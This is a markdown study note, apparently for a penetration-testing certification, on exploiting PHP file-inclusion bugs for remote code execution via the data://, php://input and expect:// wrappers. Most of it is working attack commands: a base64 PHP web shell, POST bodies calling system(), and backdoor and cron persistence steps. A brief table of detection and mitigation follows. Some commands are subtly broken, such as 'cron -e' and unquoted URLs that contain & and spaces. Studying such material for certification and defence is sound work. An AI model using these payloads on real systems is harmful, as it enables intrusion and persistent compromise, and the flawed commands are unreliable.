```markdown
---
tags:
  - cpts
  - penetration-testing
  - php-rce
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# PHP Wrappers for RCE

> **🎯 Objective:** Understand and exploit Remote Code Execution (RCE) through PHP wrappers in the context of LFI vulnerabilities.

---

## 📋 Overview

This section covers techniques to achieve RCE using PHP wrappers when an application is vulnerable to Local File Inclusion (LFI). The focus is on leveraging data, input, and expect wrappers for executing arbitrary code.

**Key Concepts:**
- **PHP Wrappers:** Special URLs that allow reading or writing files.
- **Remote Code Execution (RCE):** Executing commands remotely through a web application.
- **Local File Inclusion (LFI):** Including local files via user-controlled input parameters.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
curl -s http://target.com/index.php?page=../../../../etc/passwd | grep root
```

### Service-Specific Enumeration
```bash
curl -s http://target.com/index.php?page=data://text/plain,<?php phpinfo(); ?>
grep allow_url_include
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI vulnerability in PHP application | Full system compromise possible | High |
| Include functions with execute privileges | Direct RCE via wrappers | Critical |

### Misconfiguration Checklist
- [ ] `allow_url_include` is enabled
- [ ] `data://`, `php://input`, and `expect://` are supported
- [ ] No restrictions on include functions

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Data Wrapper RCE
```bash
# Simple command execution
curl -s http://target.com/index.php?page=data://text/plain,<?php system('id'); ?>

# Base64 encoded PHP
echo '<?php system($_GET["cmd"]); ?>' | base64
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+Cg==&cmd=whoami

# Web shell creation
curl -s http://target.com/index.php?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+Cg==&cmd=ls -la
```

### Attack Vector 2: Input Wrapper RCE
```bash
# Basic POST RCE
curl -X POST --data '<?php system("id"); ?>' "http://target.com/index.php?page=php://input"

# Advanced input wrapper usage
curl -X POST --data '<?php if(isset($_GET["cmd"])) { echo "<pre>"; system($_GET["cmd"]); echo "</pre>"; } ?>' "http://target.com/index.php?page=php://input&cmd=find / -name "*flag*" 2>/dev/null"
```

### Attack Vector 3: Expect Wrapper RCE
```bash
# Basic command execution
curl -s http://target.com/index.php?page=expect://id

# Advanced expect usage
http://target.com/index.php?page=expect://ps aux | grep apache
http://target.com/index.php?page=expect://whoami && id && pwd
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Enumerate system and find flags
curl -s http://target.com/index.php?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+Cg==&cmd=find / -name "*flag*" 2>/dev/null

# Create persistent backdoor
curl -s http://target.com/index.php?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+Cg==&cmd=echo "command" > /path/to/backdoor.sh
```

### Persistence & Lateral Movement
```bash
# Create cron job for persistence
curl -s http://target.com/index.php?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+Cg==&cmd=cron -e "* * * * * /path/to/backdoor.sh"
```

---

## 🗺️ Exam Mental Model

```text
PHP Wrappers -> LFI Vulnerability -> RCE Techniques (Data, Input, Expect) -> Privilege Escalation -> Persistence & Lateral Movement
```

> [!SUCCESS] PHP Wrapper Rule of Thumb
> Always check `allow_url_include` and test different wrappers for RCE.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Data wrapper RCE | Monitor logs for unusual data:// requests | Disable allow_url_include |
| Input wrapper RCE | Detect POST requests with PHP code in body | Validate input and sanitize user data |
| Expect wrapper RCE | Look for unexpected expect:// URLs | Disable expect extension |

---

## 🧠 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LFI vulnerabilities can be exploited using PHP wrappers.
> 2. Data, Input, and Expect wrappers are common vectors for RCE.
> 3. Always check `allow_url_include` setting in php.ini.

---

## 🔗 Related Topics

- [[LFI Vulnerabilities]]
- [[PHP Configuration Hardening]]
- [[Post-Exploitation Techniques]]

---

## 🧪 Practice

- [ ] HTB Room: PHP Wrappers
- [ ] CTF Challenge: LFI to RCE
- [ ] Reproduce exploit manually without tools
```